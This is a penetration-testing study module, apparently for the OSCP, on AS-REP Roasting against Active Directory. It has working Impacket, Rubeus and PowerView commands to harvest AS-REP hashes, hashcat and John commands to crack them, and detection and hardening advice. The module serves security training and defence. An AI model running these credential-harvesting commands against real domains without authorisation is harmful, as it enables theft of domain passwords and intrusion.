# AS-REP Roasting

**Difficulty**: Intermediate  
**Prerequisites**: [Active Directory Fundamentals](01-ad-fundamentals.md), [Kerberos Protocol](03-kerberos.md), [Password Attacks](../08-credentials/02-password-attacks.md)  
**Estimated Study Time**: 2.5 hours  

### OSCP Relevance
1. **Is this tested on the OSCP exam?** Yes, frequently appears as an initial access or privilege escalation vector in Active Directory scenarios.
2. **What exam phase does this apply to?** Initial Access or Credential Access.
3. **Typical point value / pass impact?** Can yield valid domain credentials from scratch without needing initial authenticated access if user enumeration is successful.
4. **Common exam failure modes?** Failing to test for AS-REP roasting without credentials when user lists are available, or confusing hashcat mode 18200 with 13100.

---

## Learning Objectives
1. Understand why disabling Kerberos Pre-Authentication creates an exploitable vulnerability.
2. Enumerate domain user accounts configured with `DONT_REQ_PREAUTH`.
3. Harvest encrypted AS-REP responses using Impacket `GetNPUsers.py`.
4. Crack AS-REP hashes offline using Hashcat (Mode 18200).

---

## 1. Conceptual Overview
By default, Kerberos requires pre-authentication: the client must encrypt a timestamp with their password hash before the KDC will issue a TGT (AS-REQ). This prevents unauthenticated attackers from requesting tickets arbitrarily. However, administrators sometimes configure accounts with the `Do not require Kerberos preauthentication` flag (`DONT_REQ_PREAUTH`, UAC flag `0x400000`), often for legacy application compatibility. When this flag is enabled, anyone can send an AS-REQ for that username without knowing the password, and the KDC immediately responds with an AS-REP containing an encrypted message key derived from the user's password. The attacker cracks this offline.

```
+---------------+        1. AS-REQ (No pre-auth timestamp)       +-------------------+
| Attacker      | ---------------------------------------------> | Domain Controller |
| (Unauth /     |                                                | (KDC)             |
| Low-Priv User)| <--------------------------------------------- +-------------------+
+---------------+        2. AS-REP (Contains enc-part encrypted
                                with User's Password Hash)
       |
       | 3. Extract encrypted key
       v
+---------------+
| Hashcat       | ===> Crack offline with rockyou.txt (Mode 18200)
| Cracker       | ===> Result: Plaintext User Password!
+---------------+
```

## 2. Technical Deep-Dive & Architecture
* **UserAccountControl Flag**: The attribute value on the user object in AD contains bit `0x400000` (decimal 4194304).
* **AS-REP Encrypted-Part**: The response includes `enc-part` encrypted with the user's secret key (NTLM hash or AES key). Because the attacker supplies the username in plaintext, the KDC blindly returns the encrypted block.
* **No Valid Credentials Required**: If an attacker discovers a list of valid usernames via SMB null sessions, LDAP anonymous queries, or web application enumeration, they can query the KDC for AS-REP responses for each user without providing a single password!

## 3. Hands-on Commands & Syntax
### Remote Attack (Impacket `GetNPUsers.py`)
```bash
# Scenario A: Authenticated enumeration (query AD for all vulnerable accounts)
impacket-GetNPUsers corp.local/jdoe:Password123! -dc-ip 192.168.50.70 -request -outputfile asrep_hashes.txt

# Scenario B: Unauthenticated attack using a list of usernames
impacket-GetNPUsers corp.local/ -no-pass -usersfile usernames.txt -dc-ip 192.168.50.70 -format hashcat -outputfile asrep_hashes.txt

# Inspect hash format ($krb5asrep$23$*...)
head -n 2 asrep_hashes.txt
```

### Windows Host Native / PowerShell Enumeration
```powershell
# ActiveDirectory PowerShell module
Get-ADUser -Filter 'userAccountControl -band 4194304' -Properties userAccountControl | Select-Object SamAccountName

# PowerView
Get-DomainUser -PreauthNotRequired -Properties samaccountname

# Rubeus execution
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep_hashes.txt
```

### Offline Cracking
```bash
# Hashcat (Mode 18200 for Kerberos 5 AS-REP etype 23)
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# John the Ripper
john --wordlist=/usr/share/wordlists/rockyou.txt --format=krb5asrep asrep_hashes.txt
```

## 4. Tool Walkthroughs & Options
* **Impacket `GetNPUsers.py`**:
  * `-no-pass`: Queries without authenticating.
  * `-usersfile`: Reads target usernames from a text file.
  * `-format hashcat`: Formats output specifically for hashcat ingestion.
* **Rubeus `asreproast`**:
  * `/user:<name>`: Targets an individual user.
  * `/format:hashcat`: Formats ticket for hashcat mode 18200.

## 5. Step-by-Step Practical Workflow
1. Harvest domain usernames (from web portals, email metadata, SMB shares, or RID cycling).
2. Run `GetNPUsers.py -no-pass -usersfile users.txt`.
3. If hashes are captured, immediately feed them to `hashcat -m 18200`.
4. If authenticated, query all accounts with `userAccountControl -band 4194304` to ensure 100% coverage.
5. Authenticate with newly cracked credentials.

## 6. Common Pitfalls & Defense Evasion
* *Hashcat Mode Confusion*: Using mode `13100` (TGS-REP / Kerberoasting) instead of mode `18200` (AS-REP Roasting). Hashcat will report "No hashes loaded".
* *Malformed Users File*: Ensure `usernames.txt` does not contain domain prefixes (use `jdoe`, not `corp\jdoe` or `jdoe@corp.local`).

## 7. Detection & Mitigation
* Event ID 4768: A Kerberos authentication ticket (TGT) was requested.
  * Look for Result Code `0x0` with Pre-Authentication Type `0` (None).

## 8. Hardening & Best Practices
* Ensure the checkbox `Do not require Kerberos preauthentication` is **disabled** on all user accounts in Active Directory Users and Computers (ADUC).
* Regularly audit domain accounts with PowerShell:
  `Get-ADUser -Filter 'userAccountControl -band 4194304'`.

## 9. OSCP Exam Practical Tips & Time Management
* If you have no foothold credentials but have identified usernames from an external website or email list, run `GetNPUsers.py -no-pass` before attempting password brute force. It is fast, silent, and does not lock accounts.

## 10. Exercises & Practice Scenarios
* In a test AD domain, enable `DONT_REQ_PREAUTH` on a user account, capture the hash using `GetNPUsers.py`, and crack it with `rockyou.txt`.

## 11. Real-World Penetration Testing Context
While less common than Kerberoasting, AS-REP Roasting provides an immediate external-to-internal bridge when misconfigured accounts overlap with discoverable usernames.

## 12. Edge Cases & Advanced Scenarios
* Accounts with pre-auth disabled configured with AES keys instead of RC4. Requires Hashcat mode `19800` (etype 17/18).
* > ⚠️ This topic requires additional research beyond raw source CS.txt.

## 13. Cheatsheet / Quick Reference Table
| Action | Tool | Syntax |
| :--- | :--- | :--- |
| **Unauth AS-REP Roast** | Impacket | `GetNPUsers.py corp.local/ -no-pass -usersfile users.txt -dc-ip <IP>` |
| **Auth AS-REP Roast** | Impacket | `GetNPUsers.py corp.local/user:pass -dc-ip <IP> -request` |
| **Crack Hash** | Hashcat | `hashcat -m 18200 asrep.txt rockyou.txt` |

## 14. Troubleshooting Flowchart
```
[AS-REP Roast Execution]
           |
     Did you receive hashes?
     /                    \
   [No]                  [Yes]
    |                      |
Check user list        Run hashcat -m 18200
Check if accounts have Did password crack?
pre-auth disabled       /           \
                     [Yes]         [No]
                      |             |
                Foothold gained  Try rule-based cracking
```

---

## Sources & Further Reading
* [MITRE ATT&CK: Steal or Forge Kerberos Tickets: AS-REP Roasting (T1558.004)](https://attack.mitre.org/techniques/T1558/004/)
* [HarmJ0y: Roasting AS-REPs](https://posts.specterops.io/)
* [Impacket GetNPUsers Source Code](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)
